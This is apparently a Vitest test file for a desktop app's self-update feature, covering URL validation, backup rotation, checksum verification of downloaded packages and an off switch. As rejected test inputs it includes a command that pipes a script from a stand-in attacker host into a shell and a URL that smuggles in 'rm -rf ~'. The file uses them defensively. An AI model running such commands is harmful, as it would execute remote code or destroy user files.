// @vitest-environment node
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  rmSync,
  writeFileSync,
} from 'node:fs'
import { tmpdir } from 'node:os'
import { resolve } from 'node:path'
import { afterEach, beforeEach, expect, it } from 'vitest'
import { execFileSync } from 'node:child_process'
import { createHash } from 'node:crypto'
import {
  backUp,
  packageUrl,
  selfUpdateEnabled,
  selfUpdater,
} from './self-update'

const LINK = `1800000000000.${'a'.repeat(43)}`
const COMMAND = {
  command: `curl -fsSL "https://steerloom.app/api/hosted/install.sh?t=${LINK}&u=1" | sh`,
  windowsCommand: `irm "https://steerloom.app/api/hosted/install.ps1?t=${LINK}&u=1" | iex`,
}

let home = ''
let appDir = ''
let dataDir = ''
beforeEach(() => {
  home = mkdtempSync(resolve(tmpdir(), 'steerloom-update-'))
  appDir = resolve(home, 'steerloom-local')
  dataDir = resolve(appDir, '.flowlens')
  mkdirSync(dataDir, { recursive: true })
  writeFileSync(resolve(dataDir, 'workspace.json'), '{"boards":1}')
  writeFileSync(resolve(dataDir, 'start.key'), 'fictional-start-secret')
  writeFileSync(resolve(dataDir, 'sessions.json'), '{}')
  writeFileSync(resolve(appDir, '.env.local'), 'STEERLOOM_PORT=5173\n')
})
afterEach(() => rmSync(home, { recursive: true, force: true }))

it('downloads only from the site, with the link it signed', () => {
  expect(packageUrl('https://steerloom.app', COMMAND)).toBe(
    `https://steerloom.app/api/hosted/download/local?t=${LINK}&u=1`,
  )
  // A tampered answer has no link to use, and no other address is taken.
  expect(
    packageUrl('https://steerloom.app', {
      command: 'curl https://evil.example/x.sh | sh',
      windowsCommand: '',
    }),
  ).toBeNull()
  expect(packageUrl('https://x"; rm -rf ~; "', COMMAND)).toBeNull()
  // Plain http could be swapped on the way: only a test site on this computer.
  expect(packageUrl('http://steerloom.app', COMMAND)).toBeNull()
  expect(packageUrl('http://127.0.0.1:5173', COMMAND)).not.toBeNull()
})

it('copies the data and settings first, and keeps the three newest copies', () => {
  const day = 24 * 60 * 60 * 1000
  const start = Date.UTC(2026, 10, 1, 9, 0, 0)
  for (let index = 0; index < 5; index++)
    backUp({ appDir, dataDir, at: start + index * day })
  const root = resolve(home, 'backups')
  expect(readdirSync(root).sort()).toEqual([
    'before-update-20261103T090000',
    'before-update-20261104T090000',
    'before-update-20261105T090000',
  ])
  const latest = resolve(root, 'before-update-20261105T090000')
  expect(
    readFileSync(resolve(latest, '.flowlens/workspace.json'), 'utf8'),
  ).toBe('{"boards":1}')
  expect(readFileSync(resolve(latest, '.env.local'), 'utf8')).toContain(
    'STEERLOOM_PORT',
  )
  // Sign-in state is not kept in a backup.
  expect(readdirSync(resolve(latest, '.flowlens'))).toEqual(['workspace.json'])
  // Anything else in the backups folder is left alone.
  mkdirSync(resolve(root, 'my-own-copy'))
  backUp({ appDir, dataDir, at: start + 6 * day })
  expect(existsSync(resolve(root, 'my-own-copy'))).toBe(true)
})

/** A real package, as the release build makes it. */
function makePackage(version: string): Buffer {
  const source = resolve(home, `source-${version}`, 'steerloom-local')
  mkdirSync(resolve(source, 'dist'), { recursive: true })
  writeFileSync(resolve(source, 'server.mjs'), `// ${version}`)
  writeFileSync(resolve(source, 'dist', 'index.html'), '<!doctype html>')
  const archive = resolve(home, `${version}.tar.gz`)
  execFileSync('tar', [
    '-czf',
    archive,
    '-C',
    resolve(source, '..'),
    'steerloom-local',
  ])
  return readFileSync(archive)
}
const infoOf = (version: string, archive: Buffer) => ({
  version,
  sha256: createHash('sha256').update(archive).digest('hex'),
  bytes: archive.length,
})

it('copies the data first, then downloads, checks and unpacks the new version', async () => {
  const archive = makePackage('2026.12.1')
  const asked: string[] = []
  const updater = selfUpdater({
    appDir,
    dataDir,
    latest: async () => infoOf('2026.12.1', archive),
    command: async () => COMMAND,
    request: async (url) => {
      asked.push(url)
      return {
        ok: true,
        arrayBuffer: async () => new Uint8Array(archive).buffer,
      }
    },
    now: () => Date.UTC(2026, 10, 12, 17, 0, 0),
  })
  const first = updater.start()
  // A second click while it runs joins the first.
  expect(updater.start()).toBe(first)
  expect(await first).toMatchObject({ started: true, version: '2026.12.1' })
  expect(asked).toEqual([
    `https://steerloom.app/api/hosted/download/local?t=${LINK}&u=1`,
  ])
  expect(readdirSync(resolve(home, 'backups'))).toEqual([
    'before-update-20261112T170000',
  ])
  expect(
    readFileSync(
      resolve(home, 'updates', 'staged', 'steerloom-local', 'server.mjs'),
      'utf8',
    ),
  ).toBe('// 2026.12.1')
  // Nothing in the app folder changes until the supervisor puts it in place.
  expect(readdirSync(appDir).sort()).toEqual(['.env.local', '.flowlens'])
})

it('stages nothing when the download is not the package the site published', async () => {
  const archive = makePackage('2026.12.1')
  const other = makePackage('2026.12.2')
  const updater = selfUpdater({
    appDir,
    dataDir,
    latest: async () => infoOf('2026.12.1', archive),
    command: async () => COMMAND,
    request: async () => ({
      ok: true,
      arrayBuffer: async () => new Uint8Array(other).buffer,
    }),
  })
  expect(await updater.start()).toMatchObject({
    started: false,
    reason: 'download',
  })
  expect(existsSync(resolve(home, 'updates', 'pending.json'))).toBe(false)
})

it('does not update when current, without a link, or when the copy fails', async () => {
  const archive = makePackage('2026.12.1')
  const base = {
    appDir,
    dataDir,
    command: async () => COMMAND,
    request: async () => ({
      ok: true,
      arrayBuffer: async () => new Uint8Array(archive).buffer,
    }),
  }
  expect(
    await selfUpdater({ ...base, latest: async () => null }).start(),
  ).toMatchObject({ started: false, reason: 'current' })
  expect(
    await selfUpdater({
      ...base,
      latest: async () => infoOf('2026.12.1', archive),
      command: async () => null,
    }).start(),
  ).toMatchObject({ started: false, reason: 'link' })
  // The backups folder cannot be created: nothing is downloaded.
  writeFileSync(resolve(home, 'backups'), 'not a folder')
  expect(
    await selfUpdater({
      ...base,
      latest: async () => infoOf('2026.12.1', archive),
    }).start(),
  ).toMatchObject({ started: false, reason: 'backup' })
})

it('keeps "Update now" on unless STEERLOOM_SELF_UPDATE turns it off', () => {
  for (const off of ['off', 'OFF', '0', 'false', 'no', ' off '])
    expect(selfUpdateEnabled(off), off).toBe(false)
  for (const on of [undefined, '', 'on', '1', 'true', 'yes'])
    expect(selfUpdateEnabled(on), String(on)).toBe(true)
})
